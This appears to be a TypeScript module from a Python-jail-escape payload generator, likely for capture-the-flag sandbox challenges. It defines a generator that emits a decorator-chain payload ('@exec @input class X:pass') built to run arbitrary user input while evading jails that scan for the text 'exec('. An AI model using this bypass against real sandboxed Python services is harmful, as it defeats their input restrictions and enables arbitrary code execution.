import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

/**
 * Uses Python decorator syntax to execute user input without bare
 * `exec(` / `eval(` call syntax.
 *
 * Decorators are evaluated as call expressions at class definition time,
 * but the *source text* does not contain `exec(...)` — it contains
 * `@exec` / `@input` on separate lines.  Jails that scan the input
 * string for `exec(` as a textual pattern (rather than AST analysis)
 * will miss this.
 *
 *   @exec
 *   @input
 *   class X:pass
 *
 * Desugars to:  X = exec(input(X))
 *  1. `class X:pass` creates a class
 *  2. `input(X)` prompts the user (with the class repr as prompt)
 *     and reads stdin — user types their payload
 *  3. `exec(result)` executes the user's input
 *
 * Note: requires both `exec` and `input` to be available as builtins.
 */
function generate(_code: string, limitations: LimitationState, options?: GeneratorOptions): PayloadResult | null {
  // Requires builtins — won't work if __builtins__ is blocked
  if (limitations.keywordBlacklist?.includes('__builtins__')) {
    return null;
  }

  const ctx = options?.executionContext ?? 'exec';
  // Class definition with decorators is a statement, not an expression —
  // Python's eval() cannot execute statements.
  if (ctx === 'eval') return null;

  const payload = '@exec\n@input\nclass X:pass';

  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

  return { payload, technique: 'DecoratorChain', category: 'bypass' };
}

export const bypassDecoratorChain: PayloadGenerator = {
  name: 'bypassDecoratorChain',
  description:
    'Use decorator syntax (@exec @input class X:pass) to execute user input ' +
    'without bare call syntax — bypasses text-pattern-based jails',
  category: 'bypass',
  generate,
};
